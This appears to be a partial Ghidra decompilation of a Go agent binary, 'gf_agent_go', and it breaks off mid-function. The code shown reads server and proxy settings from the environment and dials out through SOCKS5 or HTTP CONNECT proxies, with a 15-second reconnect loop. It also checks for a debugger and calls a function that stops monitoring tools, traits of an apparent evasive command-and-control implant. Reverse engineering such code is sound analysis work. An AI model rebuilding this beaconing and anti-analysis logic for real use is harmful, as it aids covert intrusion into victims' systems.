/*
 * Decompilato con Ghidra 11.4.3
 * Programma: gf_agent_go
 * Architettura: x86:LE:64:default
 * Filtro funzioni: 6bfd00-6c4500
 */

// ---- os/exec.(*ExitError).String @ 006bfd40 ----

void os_exec___ExitError__String(os_exec_ExitError *p,string ~r0)

{
  os___ProcessState__String((os_ProcessState *)p,~r0);
  return;
}

// ---- main.init @ 006bfd60 ----
int main_init(EVP_PKEY_CTX *ctx)

{
  time_Time ~r0;
  time_Time ~r0_00;
  uint8 *extraout_RAX;
  uint8 *extraout_RAX_00;
  uint8 *extraout_RAX_01;
  uint8 *extraout_RAX_02;
  uint8 *extraout_RAX_03;
  uint8 *extraout_RAX_04;
  uint8 *puVar1;
  map_string__main_execRecord extraout_RAX_05;
  map_string__main_execRecord extraout_RAX_06;
  map_string__main_execRecord pmVar2;
  map_net_Conn_bool extraout_RAX_07;
  map_net_Conn_bool extraout_RAX_08;
  map_net_Conn_bool pmVar3;
  uint64 extraout_RAX_09;
  undefined8 extraout_RAX_10;
  uint64 extraout_RAX_11;
  uint64 extraout_RAX_12;
  uint64 uVar4;
  time_Location *in_RCX;
  uint8 *in_RDX;
  uint8 *extraout_RDX_00;
  uint8 *extraout_RDX_02;
  uint8 *puVar5;
  uint8 *extraout_RDX_03;
  time_Location *unaff_RBP;
  int in_RSI;
  undefined8 *in_R11;
  long unaff_R14;
  string key;
  string key_00;
  string key_01;
  string ~r0_01;
  string ~r0_02;
  string ~r0_03;
  undefined1 in_stack_ffffffffffffffe8 [16];
  uint8 *extraout_RDX;
  uint8 *extraout_RDX_01;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
    in_RDX = extraout_RDX_03;
  }
  key.len = in_RSI;
  key.str = (uint8 *)ctx;
  ~r0_01.len = (int)in_RCX;
  ~r0_01.str = in_RDX;
  os_Getenv(key,~r0_01);
  puVar1 = extraout_RAX;
  puVar5 = extraout_RDX;
  main_serverAddr.len = 9;
  if (runtime_writeBarrier._0_4_ != 0) {
    runtime_gcWriteBarrier2();
    *in_R11 = extraout_RAX_00;
    in_R11[1] = main_serverAddr.str;
    puVar1 = extraout_RAX_00;
    in_RCX = (time_Location *)main_serverAddr.str;
    puVar5 = extraout_RDX_00;
  }
  key_00.len = in_RSI;
  key_00.str = (uint8 *)ctx;
  ~r0_02.len = (int)in_RCX;
  ~r0_02.str = puVar5;
  main_serverAddr.str = puVar1;
  os_Getenv(key_00,~r0_02);
  puVar1 = extraout_RAX_01;
  puVar5 = extraout_RDX_01;
  main_challengeKey.len = 7;
  if (runtime_writeBarrier._0_4_ != 0) {
    runtime_gcWriteBarrier2();
    *in_R11 = extraout_RAX_02;
    in_R11[1] = main_challengeKey.str;
    puVar1 = extraout_RAX_02;
    in_RCX = (time_Location *)main_challengeKey.str;
    puVar5 = extraout_RDX_02;
  }
  key_01.len = in_RSI;
  key_01.str = (uint8 *)ctx;
  ~r0_03.len = (int)in_RCX;
  ~r0_03.str = puVar5;
  main_challengeKey.str = puVar1;
  os_Getenv(key_01,~r0_03);
  main_proxyURL.len = 8;
  puVar1 = extraout_RAX_03;
  if (runtime_writeBarrier._0_4_ != 0) {
    runtime_gcWriteBarrier2();
    *in_R11 = extraout_RAX_04;
    in_R11[1] = main_proxyURL.str;
    puVar1 = extraout_RAX_04;
    in_RCX = (time_Location *)main_proxyURL.str;
  }
  main_proxyURL.str = puVar1;
  runtime_makemap_small((internal_runtime_maps_Map *)ctx);
  pmVar2 = extraout_RAX_05;
  if (runtime_writeBarrier._0_4_ != 0) {
    runtime_gcWriteBarrier2();
    *in_R11 = extraout_RAX_06;
    in_R11[1] = main_history;
    pmVar2 = extraout_RAX_06;
    in_RCX = (time_Location *)main_history;
  }
  main_history = pmVar2;
  runtime_makemap_small((internal_runtime_maps_Map *)ctx);
  pmVar3 = extraout_RAX_07;
  if (runtime_writeBarrier._0_4_ != 0) {
    runtime_gcWriteBarrier2();
    *in_R11 = extraout_RAX_08;
    in_R11[1] = main_pool;
    pmVar3 = extraout_RAX_08;
    in_RCX = (time_Location *)main_pool;
  }
  ~r0.loc = unaff_RBP;
  ~r0.wall = in_stack_ffffffffffffffe8._0_8_;
  ~r0.ext = in_stack_ffffffffffffffe8._8_8_;
  main_pool = pmVar3;
  time_Now(~r0);
  main_upSince.ext = 8;
  main_upSince.wall = extraout_RAX_09;
  if (runtime_writeBarrier._0_4_ != 0) {
    runtime_gcWriteBarrier2();
    *in_R11 = in_RCX;
    in_R11[1] = extraout_RAX_10;
  }
  ~r0_00.loc = unaff_RBP;
  ~r0_00.wall = in_stack_ffffffffffffffe8._0_8_;
  ~r0_00.ext = in_stack_ffffffffffffffe8._8_8_;
  main_upSince.loc = in_RCX;
  time_Now(~r0_00);
  main_lastRun.ext = 8;
  uVar4 = extraout_RAX_11;
  main_lastRun.wall = extraout_RAX_11;
  if (runtime_writeBarrier._0_4_ != 0) {
    runtime_gcWriteBarrier2();
    *in_R11 = in_RCX;
    in_R11[1] = extraout_RAX_12;
    uVar4 = extraout_RAX_12;
  }
  main_lastRun.loc = in_RCX;
  return (int)uVar4;
}

// ---- main.dialOut @ 006bff20 ----
void main_dialOut(string proto,string addr,time_Duration timeout,net_Conn ~r0,error ~r1)

{
  int *piVar1;
  encoding_base64_Encoding *enc;
  net_Conn ~r0_00;
  error ~r1_00;
  golang_org_x_net_proxy_Dialer forward;
  string address;
  string a2;
  string a2_00;
  string a2_01;
  string ~r0_01;
  error ~r1_01;
  __uint8 src;
  __uint8 ~r0_02;
  __interface___ a;
  error ~r1_02;
  golang_org_x_net_proxy_Dialer ~r0_03;
  net_Conn ~r0_04;
  string a3;
  string ~r0_05;
  string a3_00;
  short *in_RAX;
  undefined8 *extraout_RAX;
  long extraout_RAX_00;
  uintptr extraout_RAX_01;
  bufio_Reader *extraout_RAX_02;
  bufio_Reader *extraout_RAX_03;
  bufio_Reader *extraout_RAX_04;
  long extraout_RAX_05;
  undefined8 *extraout_RAX_06;
  internal_abi_InterfaceType *extraout_RAX_07;
  long extraout_RAX_08;
  long extraout_RAX_09;
  undefined8 *extraout_RAX_10;
  undefined **extraout_RAX_11;
  undefined8 *puVar2;
  uintptr *puVar3;
  undefined **ppuVar4;
  uint8 *extraout_RDX;
  int extraout_RDX_00;
  undefined8 *extraout_RDX_01;
  int extraout_RDX_02;
  int cap;
  void *x;
  internal_abi_ITab *extraout_RDX_03;
  uint8 *extraout_RDX_04;
  long unaff_RBX;
  long lVar5;
  long lVar6;
  internal_abi_Type *typ;
  runtime_tmpBuf *buf;
  bufio_Reader *r;
  void *in_R9;
  long unaff_R14;
  undefined8 in_XMM15_Qa;
  undefined8 in_XMM15_Qb;
  context_Context ctx;
  string a0;
  string a0_00;
  string ~r0_06;
  string a0_01;
  string a0_02;
  string s;
  string network;
  string network_00;
  string val;
  string format;
  string address_00;
  string address_01;
  string address_02;
  string address_03;
  error ~r0_07;
  net_Conn ~r0_08;
  net_Conn ~r0_09;
  error ~r1_03;
  string network_01;
  string a1;
  string a1_00;
  string a1_01;
  error ~r1_04;
  internal_abi_ITab *in_stack_fffffffffffffde8;
  uint8 *puVar9;
  void *in_stack_fffffffffffffdf0;
  int iVar10;
  internal_abi_ITab *in_stack_fffffffffffffdf8;
  void *in_stack_fffffffffffffe00;
  string in_stack_fffffffffffffe08;
  string in_stack_fffffffffffffe18;
  undefined1 local_198 [24];
  uintptr ~r0_itab;
  int req_len;
  uintptr e_itab_1;
  uintptr e_itab;
  uint8 *~r0_data;
  undefined8 *local_158;
  undefined8 *local_150;
  long local_148;
  uint8 *req_ptr;
  uint8 *e_data_1;
  uint8 *e_data;
  internal_abi_ITab local_128;
  uint8 *local_108;
  undefined8 uStack_100;
  undefined8 local_f8;
  undefined8 uStack_f0;
  undefined8 local_e8;
  undefined8 uStack_e0;
  undefined8 local_d8;
  long local_d0 [18];
  undefined8 local_40;
  undefined8 local_38;
  undefined8 local_30;
  undefined8 local_28;
  undefined **local_20;
  undefined8 *local_18 [2];
  bool needzero;
  uint8 *puVar7;
  net_http_Request *req;
  uintptr size;
  bufio_Reader *pbVar8;
  
  address_00.len = (internal_abi_ITab *)addr.len;
  puVar9 = addr.str;
  lVar5 = proto.len;
  network_00.str = proto.str;
  while (iVar10 = main_proxyURL.len, local_198 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
    puVar9 = extraout_RDX_04;
  }
  if ((((unaff_RBX != 3) || (*in_RAX != 0x6374)) || ((char)in_RAX[1] != 'p')) ||
     (puVar9 = (uint8 *)main_proxyURL.len, main_proxyURL.len == 0)) {
    if (0 < lVar5) {
      ~r0_00.data = in_stack_fffffffffffffdf0;
      ~r0_00.tab = in_stack_fffffffffffffde8;
      ~r1_02.data = in_stack_fffffffffffffe00;
      ~r1_02.tab = in_stack_fffffffffffffdf8;
      address_00.str = puVar9;
      net_DialTimeout(proto,address_00,timeout,~r0_00,~r1_02);
      return;
    }
    ~r1_00.data = in_stack_fffffffffffffdf0;
    ~r1_00.tab = in_stack_fffffffffffffde8;
    address_01.len = (int)address_00.len;
    address_01.str = puVar9;
    ~r0_08.data = in_R9;
    ~r0_08.tab = (internal_abi_ITab *)timeout;
    net_Dial(proto,address_01,~r0_08,~r1_00);
    return;
  }
  ~r1_03.data = (void *)timeout;
  ~r1_03.tab = address_00.len;
  lVar6 = lVar5;
  net_url_Parse(proto,(net_url_URL *)main_proxyURL.len,~r1_03);
  if (iVar10 != 0) {
    ~r1_01.data = in_stack_fffffffffffffdf0;
    ~r1_01.tab = in_stack_fffffffffffffde8;
    network_00.len = lVar6;
    address_03.len = (int)address_00.len;
    address_03.str = extraout_RDX;
    ~r0_09.data = in_R9;
    ~r0_09.tab = (internal_abi_ITab *)timeout;
    net_Dial(network_00,address_03,~r0_09,~r1_01);
    return;
  }
  piVar1 = (int *)*extraout_RAX;
  if (extraout_RAX[1] == 6) {
    if ((*piVar1 == 0x6b636f73) && ((short)piVar1[1] == 0x3573)) {
LAB_006c0031:
      puVar2 = (undefined8 *)extraout_RAX[4];
      if (puVar2 == (undefined8 *)0x0) {
        puVar2 = (undefined8 *)0x0;
      }
      else {
        local_30 = puVar2[2];
        local_28 = puVar2[3];
        local_40 = *puVar2;
        local_38 = puVar2[1];
        puVar2 = &local_40;
      }
      puVar9 = (uint8 *)extraout_RAX[5];
      forward.data = in_stack_fffffffffffffdf0;
      forward.tab = in_stack_fffffffffffffde8;
      ~r0_03.data = in_stack_fffffffffffffe00;
      ~r0_03.tab = in_stack_fffffffffffffdf8;
      network.len = (int)puVar2;
      network.str = (uint8 *)extraout_RAX[6];
      address_02.len = (int)puVar9;
      address_02.str = puVar9;
      golang_org_x_net_proxy_SOCKS5
                (network,address_02,(golang_org_x_net_proxy_Auth *)&PTR_DAT_00a8b768,forward,~r0_03,
                 (error)in_stack_fffffffffffffe08);
      if (puVar9 != (uint8 *)0x0) {
        return;
      }
      (**(code **)(extraout_RAX_00 + 0x18))
                (address_00.len,network_00.str,*(code **)(extraout_RAX_00 + 0x18),3);
      return;
    }
  }
  else if (((extraout_RAX[1] == 7) && (*piVar1 == 0x6b636f73)) &&
          (((short)piVar1[1] == 0x3573 && (*(char *)((long)piVar1 + 6) == 'h')))) goto LAB_006c0031;
  address.len = (int)in_stack_fffffffffffffdf0;
  address.str = (uint8 *)in_stack_fffffffffffffde8;
  ~r0_04.data = in_stack_fffffffffffffe00;
  ~r0_04.tab = in_stack_fffffffffffffdf8;
  ctx.data = local_d0;
  ctx.tab = (internal_abi_ITab *)0x3;
  network_01.len = extraout_RAX[5];
  network_01.str = (uint8 *)&runtime_zerobase;
  puVar3 = &runtime_zerobase;
  local_150 = extraout_RAX;
  local_d0[0] = lVar5;
  net___Dialer__DialContext
            ((net_Dialer *)&DAT_007360df,ctx,network_01,address,~r0_04,
             (error)in_stack_fffffffffffffe08);
  if (puVar3 != (uintptr *)0x0) {
    return;
  }
  ~r0_data = (uint8 *)&PTR_DAT_00a8dc68;
  puVar9 = &DAT_00736009;
  iVar10 = 2;
  a2.len = 2;
  a2.str = &DAT_00736009;
  a3.len = (int)in_stack_fffffffffffffe00;
  a3.str = (uint8 *)in_stack_fffffffffffffdf8;
  a0.len = (int)&DAT_00736009;
  a0.str = network_00.str;
  a1.len = (int)
           " HTTP/1.1\r\nHost: proxy CONNECT: %s%s -> %s:%s (%ds)/proc/self/statusRandomized-NoALPNdecryption failedhandshake failureillegal parametermissing extensionunrecognized nameurlmaxqueryparamsTransfer-EncodingIf-Modified-Sincemessage too large/etc/ssl/cert.peminvalid BMPStringinvalid IA5String0123456789ABCDEFX0123456789abcdefxreflect.Value.Intpidfd_send_signal\nos/exec.Command(exec: killing Cmdexec: not startedcontainermaxprocsgoroutine profileAllThreadsSyscallGC assist markingselect (no cases)sync.RWMutex.Lockwait for GC cycletrace proc statusSIGINT: interruptSIGBUS: bus errorSIGCONT: continuesync.(*Cond).Wait: missing method invalid addrBytesinvalid wordBytesnotetsleepg on g0bad TinySizeClassimmortal metadataruntime: pointer g already scannedmark - bad statusscanObject n == 0swept cached spanmarkBits overflowruntime: summary[runtime: level = , p.searchAddr = futexwakeup addr=, 0, {interval: {ns}}, nil) errno=results: got {r1=internal/runtime/removed GODEBUG \"thread exhaustionlocked m0 woke upentersyscallblock spinningthreads=gp.waiting != niltaggedPointerPackunknown caller pcstack: frame={sp:trace arena allocruntime: nameOff runtime: typeOff runtime: textOff invalid bit size corrupt zip file fractional second060102150405Z0700at start of valueheartbeat_requestuser_mapping_data%%!%c(big.Int=%s)assertion failureINVALID_ARGUMENTSNEEDS_MORE_OUTPUTunknown type kindreflect: call of reflect.Value.Lenreflect: New(nil)multipartmaxpartsNewConnContextKeytransfer-encodingunexpected resultunsupported curveinteger too largeexec format errorpermission deniedno data availablestale file handlewrong medium type1192092895507812559604644775390625 from a write of winreadlinkvolumedivisor too largemlkem: PCT failedKAS-ECC-SSC P-256unknown option %Tif-modified-sincechallenge recv: %vheartbeat send: %vunexpected messageexport restrictioninvalid character invalid IP-literalbufio: buffer fullcannot be negativeconnection refusedbad Content-Lengthx509negativeserial/etc/pki/tls/certsreflect.Value.Uintserver misbehaving/etc/nsswitch.confinvalid cr..." /* TRUNCATED STRING LITERAL */
  ;
  a1.str = &DAT_00000008;
  pbVar8 = (bufio_Reader *)0x739e51;
  ~r0_itab = extraout_RAX_01;
  runtime_concatstring5
            ((runtime_tmpBuf *)address_00.len,a0,a1,a2,a3,in_stack_fffffffffffffe08,
             in_stack_fffffffffffffe18);
  puVar2 = (undefined8 *)local_150[4];
  r = extraout_RAX_02;
  req_ptr = (uint8 *)0x736d18;
  if (puVar2 != (undefined8 *)0x0) {
    req_len = (long)
              "expiresrefererrefreshGF_PROXYCONNECT read: %vrecv: %shttp/1.1CurveID(finishedspdy/3.1NO_PROXYno_proxyhijackedLocationno-cachetlsmlkemSHA1-RSADSA-SHA1DNS nameGoStringnetedns0[::1]:53invalid address raw-readsendfilereadfromunixgramsignal: readlinkscavengepollDescsynctesttraceBufdeadlockraceFinipanicnilcgocheckrunnable is not  pointer, errno=BAD RANK status unknown(trigger= npages= nalloc= nfreed=) errno=[signal  newval= mcount= bytes, \n-----\n\n stack=[ minLC=  maxpc=  packed= -> ptr=\tstack=[ minutes status= etypes ParseIntstrconv.parsing nil PoolThursdaySaturdayFebruaryNovemberDecember%!Month(MD5+SHA1SHA3-224SHA3-256SHA3-384SHA3-512avx512cdavx512eravx512pfavx512vlavx512bwavx512dqexporterECDH PCTcert_req1609Dot2ReservedNO_ERRORDISTANCECL_SPACERESERVEDbrotli: offsets:Receivedreadbuf:CTR_DRBGSHA2-2562.5.4.102.5.4.112.5.4.17no anode/uid_map/gid_map48828125infinityClassANYQuestionoverflownet/httpgo/buildx509sha1tlskyberSHA2-512Infinityif-matchif-rangelocation#fips140GF_SERVERMemTotal:wiresharksystemctlQQBrowser%s %x %x\nHandshake%s %q: %sempty urlsucceededML-DSA-44ML-DSA-65ML-DSA-87MLKEM1024config_idKeyUsage(files,dnsdns,filesipv6-icmpattempts:fork/execcontinued#execwait/dev/nulltimerSendpollCachetypelinksprofBlockstackpoolhchanLeafwbufSpansxRegAllocspanSPMCsGC (idle)mSpanDeadinittracescavtracepanicwaitchan sendpreemptedcoroutinesignal 32signal 33signal 34signal 35signal 36signal 37signal 38signal 39signal 40signal 41signal 42signal 43signal 44signal 45signal 46signal 47signal 48signal 49signal 50signal 51signal 52signal 53signal 54signal 55signal 56signal 57signal 58signal 59signal 60signal 61signal 62signal 63signal 64copystackLINUX_2.6interfacefinalizer ms cpu,  (forced) wbuf1.n= wbuf2.n= s.limit= s.state= B work ( B exp.)  marked   unmarked in use)\n, size = bad prune, tail = newosprocrecover:  not in [ , goid= ctxt != 0, oldval=, newval= threads=: status= blocked= lockedg=atomicor8 runtime= sigcode= m->curg=(unknown)total < 0traceback (leaked)(durable)} stack=[ gp.goid= lockedm=ParseUintWednesdaySeptemberlocaltimed.nx..." /* TRUNCATED STRING LITERAL */
              + 0x1d;
    enc = (encoding_base64_Encoding *)*puVar2;
    a2_00.len = iVar10;
    a2_00.str = puVar9;
    ~r0_05.len = (int)in_stack_fffffffffffffe00;
    ~r0_05.str = (uint8 *)in_stack_fffffffffffffdf8;
    a0_00.len = (int)puVar2;
    a0_00.str = &DAT_00000001;
    puVar7 = &DAT_00000001;
    req_ptr = (uint8 *)extraout_RAX_02;
    runtime_concatstring3
              ((runtime_tmpBuf *)&DAT_00755908,a0_00,*(string *)(puVar2 + 1),a2_00,~r0_05);
    src.len = iVar10;
    src.array = puVar9;
    src.cap = (int)in_stack_fffffffffffffdf8;
    ~r0_06.len = (int)encoding_base64_StdEncoding;
    ~r0_06.str = puVar7;
    encoding_base64___Encoding__EncodeToString(enc,src,~r0_06);
    a2_01.len = iVar10;
    a2_01.str = puVar9;
    a3_00.len = (int)in_stack_fffffffffffffe00;
    a3_00.str = (uint8 *)in_stack_fffffffffffffdf8;
    a0_01.len = extraout_RDX_00;
    a0_01.str = &DAT_0000001b;
    a1_00.len = (int)extraout_RAX_03;
    a1_00.str = (uint8 *)req_len;
    pbVar8 = extraout_RAX_03;
    runtime_concatstring4
              ((runtime_tmpBuf *)&DAT_0073e48a,a0_01,a1_00,a2_01,a3_00,in_stack_fffffffffffffe08);
    r = extraout_RAX_04;
    puVar2 = extraout_RDX_01;
  }
  buf = (runtime_tmpBuf *)&DAT_00736009;
  ~r0_01.len = iVar10;
  ~r0_01.str = puVar9;
  a0_02.len = (int)puVar2;
  a0_02.str = (uint8 *)0x2;
  req = (net_http_Request *)0x2;
  a1_01.len = (int)pbVar8;
  a1_01.str = req_ptr;
  runtime_concatstring2((runtime_tmpBuf *)&DAT_00736009,a0_02,a1_01,~r0_01);
  ~r0_02.len = iVar10;
  ~r0_02.array = puVar9;
  ~r0_02.cap = (int)in_stack_fffffffffffffdf8;
  s.len = extraout_RDX_02;
  s.str = (uint8 *)req;
  runtime_stringtoslicebyte(buf,s,~r0_02);
  (**(code **)(~r0_itab + 0x50))();
  if (extraout_RAX_05 != 0) {
    (**(code **)(~r0_itab + 0x18))();
    return;
  }
  if (~r0_itab == 0) {
    local_20 = (undefined **)0x0;
  }
  else {
    req = *(net_http_Request **)main__typeAssert_0;
    r = (bufio_Reader *)(ulong)*(uint *)(~r0_itab + 0x10);
    do {
      pbVar8 = r;
      r = (bufio_Reader *)(((ulong)pbVar8 & (ulong)req) * 0x10);
      lVar5 = *(long *)((long)&(r->buf).len + (long)main__typeAssert_0);
      if (lVar5 == *(long *)(~r0_itab + 8)) {
        local_20 = *(undefined ***)((long)&(r->buf).cap + (long)main__typeAssert_0);
        goto LAB_006c0361;
      }
      r = (bufio_Reader *)((long)&(pbVar8->buf).array + 1);
    } while (lVar5 != 0);
    runtime_typeAssert((internal_abi_TypeAssert *)r,(internal_abi_Type *)req,
                       (internal_abi_ITab *)main__typeAssert_0);
    local_20 = extraout_RAX_11;
  }
LAB_006c0361:
  if ((local_20 == &PTR_DAT_00a8b788) && (0xfff < *(long *)(~r0_data + 8))) {
    ppuVar4 = &PTR_DAT_00a8b788;
  }
  else {
    runtime_newobject((internal_abi_Type *)r,req);
    local_158 = extraout_RAX_06;
    runtime_makeslice((internal_abi_Type *)r,(int)req,cap,(void *)0x1000);
    local_128.Type = (internal_abi_Type *)0x1000;
    local_128.Hash = 0x1000;
    local_128._20_4_ = 0;
    local_128.Fun[0] = (uintptr)local_20;
    local_108 = ~r0_data;
    uStack_e0 = 0xffffffffffffffff;
    local_d8 = 0xffffffffffffffff;
    local_128.Inter = extraout_RAX_07;
    uStack_100 = in_XMM15_Qb;
    local_f8 = in_XMM15_Qa;
    uStack_f0 = in_XMM15_Qb;
    local_e8 = in_XMM15_Qa;
    if (runtime_writeBarrier._0_4_ != 0) {
      runtime_wbMove((internal_abi_Type *)&DAT_00a78c98,local_158,&local_128);
    }
    ppuVar4 = (undefined **)&local_128;
    *local_158 = local_128.Inter;
    local_158[1] = local_128.Type;
    local_158[2] = local_128._16_8_;
    local_158[3] = local_128.Fun[0];
    local_158[4] = local_108;
    local_158[5] = uStack_100;
    local_158[6] = local_f8;
    local_158[7] = uStack_f0;
    local_158[8] = local_e8;
    local_158[9] = uStack_e0;
    local_158[9] = uStack_e0;
    local_158[10] = local_d8;
  }
  ~r1_04.data = pbVar8;
  ~r1_04.tab = (internal_abi_ITab *)ppuVar4;
  net_http_ReadResponse(r,req,(net_http_Response *)~r0_data,~r1_04);
  local_148 = extraout_RAX_08;
  (**(code **)(*(long *)(extraout_RAX_08 + 0x40) + 0x18))();
  if (*(long *)(local_148 + 0x10) != 200) {
    (**(code **)(~r0_itab + 0x18))();
    val.len = (int)req;
    val.str = (uint8 *)r;
    runtime_convTstring(val,x);
    local_18[0] = &DAT_00a493a8;
    a.len = iVar10;
    a.array = (interface___ *)puVar9;
    a.cap = (int)in_stack_fffffffffffffdf8;
    format.len = 1;
    format.str = &DAT_00000001;
    typ = (internal_abi_Type *)&DAT_00000001;
    size = 1;
    ~r0_07.data = local_18;
    ~r0_07.tab = extraout_RDX_03;
    fmt_errorf(format,a,~r0_07);
    if (extraout_RAX_09 == 0) {
      runtime_mallocgcSmallScanNoHeaderSC2(size,typ,needzero,&DAT_00000001);
      extraout_RAX_10[1] = 0x11;
      *extraout_RAX_10 =
           "proxy CONNECT: %s%s -> %s:%s (%ds)/proc/self/statusRandomized-NoALPNdecryption failedhandshake failureillegal parametermissing extensionunrecognized nameurlmaxqueryparamsTransfer-EncodingIf-Modified-Sincemessage too large/etc/ssl/cert.peminvalid BMPStringinvalid IA5String0123456789ABCDEFX0123456789abcdefxreflect.Value.Intpidfd_send_signal\nos/exec.Command(exec: killing Cmdexec: not startedcontainermaxprocsgoroutine profileAllThreadsSyscallGC assist markingselect (no cases)sync.RWMutex.Lockwait for GC cycletrace proc statusSIGINT: interruptSIGBUS: bus errorSIGCONT: continuesync.(*Cond).Wait: missing method invalid addrBytesinvalid wordBytesnotetsleepg on g0bad TinySizeClassimmortal metadataruntime: pointer g already scannedmark - bad statusscanObject n == 0swept cached spanmarkBits overflowruntime: summary[runtime: level = , p.searchAddr = futexwakeup addr=, 0, {interval: {ns}}, nil) errno=results: got {r1=internal/runtime/removed GODEBUG \"thread exhaustionlocked m0 woke upentersyscallblock spinningthreads=gp.waiting != niltaggedPointerPackunknown caller pcstack: frame={sp:trace arena allocruntime: nameOff runtime: typeOff runtime: textOff invalid bit size corrupt zip file fractional second060102150405Z0700at start of valueheartbeat_requestuser_mapping_data%%!%c(big.Int=%s)assertion failureINVALID_ARGUMENTSNEEDS_MORE_OUTPUTunknown type kindreflect: call of reflect.Value.Lenreflect: New(nil)multipartmaxpartsNewConnContextKeytransfer-encodingunexpected resultunsupported curveinteger too largeexec format errorpermission deniedno data availablestale file handlewrong medium type1192092895507812559604644775390625 from a write of winreadlinkvolumedivisor too largemlkem: PCT failedKAS-ECC-SSC P-256unknown option %Tif-modified-sincechallenge recv: %vheartbeat send: %vunexpected messageexport restrictioninvalid character invalid IP-literalbufio: buffer fullcannot be negativeconnection refusedbad Content-Lengthx509negativeserial/etc/pki/tls/certsreflect.Value.Uintserver misbehaving/etc/nsswitch.confinvalid criteria: adaptives..." /* TRUNCATED STRING LITERAL */
      ;
    }
    return;
  }
  return;
}

// ---- main.main @ 006c06a0 ----
void main_main(void)

{
  char extraout_AL;
  internal_abi_ITab *extraout_RAX;
  long extraout_RAX_00;
  long extraout_RAX_01;
  internal_abi_ITab *extraout_RAX_02;
  internal_abi_ITab *piVar1;
  uint8 *in_RDX;
  uint8 *extraout_RDX_00;
  uint8 *extraout_RDX_01;
  ulong extraout_RDX_02;
  uint8 *extraout_RDX_03;
  uint8 *extraout_RDX_06;
  uint8 *extraout_RDX_07;
  int in_RSI;
  internal_abi_ITab *piVar3;
  void *in_R8;
  long unaff_R14;
  net_Conn ~r0_00;
  string tag;
  string format;
  string tag_00;
  string tag_01;
  net_Conn c;
  string format_00;
  string tag_02;
  net_Conn c_00;
  string msg;
  string ~r0_01;
  string msg_00;
  string msg_01;
  error ~r0_02;
  string ~r0_03;
  string msg_02;
  error ~r1;
  __interface___ in_stack_ffffffffffffff78;
  uintptr c_itab;
  uint8 *c_data;
  undefined8 *local_48;
  undefined **ppuStack_40;
  undefined8 *local_38;
  undefined **ppuStack_30;
  undefined *local_28;
  long local_18;
  undefined8 uStack_10;
  uint8 *extraout_RDX;
  uint8 *puVar2;
  uint8 *extraout_RDX_04;
  uint8 *extraout_RDX_05;
  uint64 val;
  crypto_tls_Config *~r0;
  
  while (&stack0xfffffffffffffff8 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
    in_RDX = extraout_RDX_07;
  }
  tag.len = in_RSI;
  tag.str = &DAT_00000015;
  val = 0x15;
  msg.len = (int)
            "starting node processmalformed command: %sdecompression failureunsupported extensionbufio: negative countunknown address type command not supportedtls: KeyLogWriter: %wMLDSA44MLDSA65MLDSA87cipher_suites aead_idinvalid NumericStringinvalid ASN.1 elementinvalid ASN.1 integerinvalid ASN.1 BOOLEANx509: invalid versionunsupported operationreflect.Value.Complexsingle-request-reopenparsenetlinkrouteattrexec: already startednegative shift amountdataindependenttimingsystem goroutine wait/gc/heap/allocs:bytesruntime: work.nwait=  previous allocCount=, levelBits[level] = runtime: searchIdx = profiler hash bucketsdefer on system stackpanic on system stackasync stack too large_cgo_unsetenv missingstartm: m is spinningstartlockedm: m has pfindRunnable: wrong ppreempt at unknown pcreleasep: invalid argcheckdead: runnable gruntime: newstack at runtime: newstack sp=runtime: confused by timer data corruptiontime zone offset hourkey is not comparablemessage limit reachedbrotli: invalid stateEXUBERANT_META_NIBBLEunexpected block sizebuilding table %v: %vIPv4 address too longunexpected slice size of unexported methodunexpected value stepreflect.Value.Pointerreflect.Value.SetUintmldsa: nil public keyunsupported AEAD %04xsequence tag mismatchbad type in compare: block device requiredread-only file systempackage not installedlink has been severedstate not recoverabletrace/breakpoint trapuser defined signal 1user defined signal 2virtual timer expired/proc/self/setgroups"
  ;
  msg.str = in_RDX;
  main_writeLog(tag,msg);
  local_48 = &DAT_00a493a8;
  ppuStack_40 = &PTR_s_linuxamd64pkillstarttls__Early_s_00756910;
  local_38 = &DAT_00a493a8;
  ppuStack_30 = &PTR_s_amd64pkillstarttls__Early_s__sh2_00756920;
  runtime_convT64(val,&PTR_s_linuxamd64pkillstarttls__Early_s_00756910);
  local_28 = &DAT_00a495e8;
  format.len = 3;
  format.str = (uint8 *)0x3;
  piVar3 = (internal_abi_ITab *)0x3;
  ~r0_01.len = (int)&local_48;
  ~r0_01.str = &DAT_00a495e8;
  fmt_Sprintf(format,in_stack_ffffffffffffff78,~r0_01);
  tag_00.len = (int)piVar3;
  tag_00.str = &DAT_0000001b;
  ~r0 = (crypto_tls_Config *)&DAT_0000001b;
  msg_00.len = (int)extraout_RAX;
  msg_00.str = extraout_RDX;
  piVar1 = extraout_RAX;
  main_writeLog(tag_00,msg_00);
  main_debuggerPresent(SUB81(~r0,0));
  if (extraout_AL != '\0') {
    tag_01.len = (int)piVar3;
    tag_01.str = &DAT_00000027;
    ~r0 = (crypto_tls_Config *)&DAT_00000027;
    msg_01.len = (int)&DAT_007449ee;
    msg_01.str = extraout_RDX_00;
    piVar1 = (internal_abi_ITab *)&DAT_007449ee;
    main_writeLog(tag_01,msg_01);
    os_Exit(1);
  }
  main_stopMonitorTools();
  runtime_newproc((runtime_funcval *)&PTR_main_registerService_00a8f1b0);
  main_buildTLSConfig(~r0);
  puVar2 = extraout_RDX_01;
  if (extraout_RAX_00 == 0) {
    return;
  }
  do {
    do {
      while (~r0_00.data = puVar2, ~r0_00.tab = piVar3, ~r1.data = in_R8, ~r1.tab = piVar1,
            main_dialServer(~r0,~r0_00,~r1), piVar1 != (internal_abi_ITab *)0x0) {
        time_Sleep(15000000000);
        puVar2 = extraout_RDX_03;
      }
      c.data = piVar3;
      c.tab = (internal_abi_ITab *)~r0;
      ~r0_02.data = (void *)0x0;
      ~r0_02.tab = (internal_abi_ITab *)extraout_RDX_02;
      main_runSession(c,~r0_02);
      puVar2 = extraout_RDX_04;
    } while (extraout_RAX_01 == 0);
    local_18 = extraout_RAX_01;
    if (extraout_RAX_01 != 0) {
      local_18 = *(long *)(extraout_RAX_01 + 8);
    }
    format_00.len = 1;
    format_00.str = &DAT_00000001;
    piVar3 = (internal_abi_ITab *)&DAT_00000001;
    ~r0_03.len = (int)&local_18;
    ~r0_03.str = extraout_RDX_04;
    uStack_10 = 4;
    fmt_Sprintf(format_00,in_stack_ffffffffffffff78,~r0_03);
    tag_02.len = (int)piVar3;
